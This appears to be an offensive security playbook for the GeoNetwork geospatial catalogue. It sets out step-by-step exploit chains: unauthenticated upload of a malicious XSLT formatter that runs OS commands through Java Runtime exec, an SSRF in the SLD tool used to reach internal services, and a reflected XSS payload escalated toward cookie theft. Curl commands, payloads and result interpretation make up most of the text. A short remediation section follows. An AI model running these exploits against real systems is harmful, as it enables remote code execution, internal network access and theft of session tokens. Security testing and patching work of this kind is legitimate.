# GeoNetwork Field Playbook

Java/Spring geospatial metadata catalogue. Metadata records are UUID-identified and public records are readable without authentication. Most application routes are portal-scoped below `/<portal>/api` (commonly `/srv/api`). XSLT formatters convert records into HTML, text, or XML.

## Route map

| Route | Purpose | Auth expectation |
|---|---|---|
| `GET /srv/api/records/{uuid}` | Fetch one metadata record | Anonymous for public records |
| `POST /srv/api/formatters` | Create/upload a formatter (multipart `file`) | Should require `UserAdmin` |
| `GET /srv/api/records/{uuid}/formatters/{formatter}` | Render a record through a named formatter | Anonymous for public records |
| `POST /srv/api/tools/ogc/sld` | SLD tool: server-side WMS fetch (`url`, `layers`, `filters`) | Should require `UserAdmin` |
| `GET /srv/eng/catalog.search` | Portal search / UI config endpoint | Anonymous |
| `GET /srv/api/formatters/{name}` (list/update/delete variants) | Formatter administration | Should require `UserAdmin` |

Deployments may sit below a context path such as `/geonetwork`. Preserve the prefix in every request.

## Pre-auth RCE via formatter upload + unsafe XSLT

### When to use

Target runs GeoNetwork with a portal path reachable without authentication, and you want to confirm whether formatter creation is protected and whether the XSLT engine executes Java extension functions.

### Preconditions

- `POST /<portal>/api/formatters` accepts unauthenticated multipart uploads (vulnerable versions: 4.2.x < 4.2.17, 4.4.x < 4.4.12).
- The XSLT runtime is Saxon with `ALLOW_EXTERNAL_FUNCTIONS` at its documented default (enabled) and JAXP secure processing not enabled — i.e. the stylesheet can reach Java extension functions.
- A public record UUID exists and is anonymously retrievable.

### Actions

1. Confirm portal and route shape. Expect `401`/`403` on a patched instance; note the exact context path.
2. Collect a public record UUID from an anonymous catalogue result, then confirm it:
   ```
   GET /srv/api/records/{uuid}
   ```
3. Build a harmless proof stylesheet using Saxon's Java extension primitive (marker command, delay, or controlled callback — not destructive):
   ```xml
   <?xml version="1.0" encoding="UTF-8"?>
   <xsl:stylesheet version="1.0"
       xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
       xmlns:rt="java:java.lang.Runtime"
       exclude-result-prefixes="rt"
       xsl:extension-element-prefixes="rt">
     <xsl:template match="/">
       <xsl:value-of select="rt:exec('id')"/>
     </xsl:template>
   </xsl:stylesheet>
   ```
   Save as `htproof.xsl`. The command runs as the GeoNetwork service user.
4. Upload the stylesheet. The formatter name is derived from the uploaded filename; a raw `.xsl` is installed as `view.xsl` under that name, so the name becomes `htproof`:
   ```
   base='https://target/geonetwork'

   curl -ik -F 'file=@htproof.xsl;filename=htproof.xsl' \
   "$base/srv/api/formatters"
   ```
5. Trigger execution independently through the public formatter-render route:
   ```
   curl -ik \
   "$base/srv/api/records/PUBLIC_RECORD_UUID/formatters/htproof"
   ```
6. Interpret results: HTTP 200 with marker output ⇒ code execution. HTTP 401/403 on the upload ⇒ method-level authorization is present. HTTP 200 on upload but no execution ⇒ the XSLT engine blocks external functions (patched or hardened config).

### Notes for the operator

- The file need not land in a webroot: unauthorized formatter creation plus a public formatter-render route is the complete chain.
- The record supplies only valid XML input; the attacker-selected formatter supplies the executable transformation.
- A formatter ZIP containing `view.xsl` is also accepted.

## White-box audit pattern for Spring method-level authorization

### When to use

You have source or a decompiled artifact for a Spring controller and want to locate missing authorization annotations efficiently.

### Actions

1. Enumerate every mapped method in the controller class.
2. Compare authorization annotations across methods; treat each method independently rather than trusting the controller's administrative purpose.
3. Flag create/import/upload and any method that writes a file or persists user-supplied content.
4. Trace each written artifact forward: is it later parsed, compiled, included, or executed?
5. Record the method name, HTTP mapping, and parameter names — those become the multipart field and file names for a live test.

## SLD tool SSRF

### When to use

You need to prove the server performs outbound HTTP requests on your behalf, and internal/loopback destinations are explicitly in scope.

### Preconditions

- `POST /<portal>/api/tools/ogc/sld` accepts form field `url` (vulnerable versions: 4.2.x < 4.2.17, 4.4.x < 4.4.12).
- The endpoint forwards the URL to `SLDUtil.parseSLD()`, which appends `service=WMS`, `request=GetStyles`, `version=1.1.1`, `layers=<value>` and issues an HTTP GET with no allowlist, scheme validation, or private-address restriction.

### Actions

1. Send a controlled callback URL and watch for the inbound hit on your collaborator:
   ```
   curl -ik -X POST 'https://target/geonetwork/srv/api/tools/ogc/sld' \
   -H 'Content-Type: application/x-www-form-urlencoded' \
   --data-urlencode 'url=https://COLLABORATOR.example/probe' \
   --data-urlencode 'layers=proof' \
   --data-urlencode 'filters={"filters":[]}'
   ```
2. Confirm receipt: the callback shows `service=WMS`, `request=GetStyles`, `version=1.1.1`, `layers=proof`.
3. Escalate only to in-scope destinations — loopback, link-local, internal services.
4. Expect a partially non-blind result: GeoNetwork reads the response body, parses it as XML, stores the transformed SLD, and returns a download URL for compatible XML output. Non-XML responses still prove reachability but normally fail before content is returned.
5. In-scope payoff: point `url` at an internal WMS/GetCapabilities or metadata service and use the returned SLD URL to read the response content.

### Distinguishing outcomes

| Observation | Interpretation |
|---|---|
| Callback received, non-XML body | Blind-ish SSRF confirmed; content not returned |
| Callback received, XML body returned via SLD URL | Full read SSRF confirmed |
| No callback, `4xx` | Endpoint patched or requires authorization |

## Reflected XSS in JavaScript context (`catalog.search`)

### When to use

You need to demonstrate script execution in a JavaScript argument position, where closing the `</script>` tag is unnecessary or filtered.

### Preconditions

- Public route `GET /<portal>/eng/catalog.search` reflects `uiconfig` into the first JavaScript argument of `gnGlobalSettings.init(...)` (vulnerable versions: 4.2.x < 4.2.17, 4.4.x < 4.4.12).

### Actions

1. Deliver the payload as a URL parameter, keeping the argument syntactically valid. The comma operator runs the first expression and yields the expected value type:
   ```
   GET /srv/eng/catalog.search?uiconfig=%28alert%281%29%2C%7B%7D%29 HTTP/1.1
   Host: target
   ```
2. Generalize the pattern to any JavaScript-context injection: use `(SIDE_EFFECT,VALUE_OF_EXPECTED_TYPE)` — the first expression executes, the second supplies the type the surrounding call requires.
3. Escalate to cookie theft if the deployment sets a non-`HttpOnly` `XSRF-TOKEN` cookie — same-origin script can read it and replay it in authenticated requests. Impact then extends beyond an alert box.

## Affected versions and remediation

| Primitive | Affected versions documented by advisory | Fixed in |
|---|---|---|
| Unauthorized formatter upload | GeoNetwork 4.2.x below 4.2.17; 4.4.x below 4.4.12 | 4.2.17, 4.4.12, or later supported release |
| Unsafe Saxon XSLT processing (RCE chain) | Same as above | 4.2.17, 4.4.12, or later supported release |
| Unauthenticated SSRF in SLD tool | Same as above | 4.2.17, 4.4.12, or later supported release |
| Reflected XSS via `uiconfig` | Same as above | 4.2.17, 4.4.12, or later supported release |

### Interim controls

- Reverse proxy: deny unauthenticated `POST`, `PUT`, and `PATCH` to the exact `/geonetwork/srv/api/formatters` route. This disables legitimate formatter administration until patched.
- Application fixes require both: `UserAdmin` authorization enforced on formatter creation, and XSLT sandboxing with secure processing enabled plus external functions disabled.
- The SSRF fix removes the server-side WMS-fetch path entirely rather than relying on URL filtering.

### Version identification

| Signal | Command / location |
|---|---|
| Banner / version endpoint | `GET /srv/api/site` , `GET /<portal>/api/records/{uuid}` response headers, `WEB-INF/web.xml` or `pom.xml` on disk |
| Formatter directory listing | `GET /srv/api/formatters` |
| Saxon config | Saxon `9.5` configuration feature `ALLOW_EXTERNAL_FUNCTIONS` (default enabled unless explicitly disabled) |
| GeoNetwork version string | `GET /srv/eng/catalog.search` HTML/JS, `geonetwork.war` META-INF manifest |
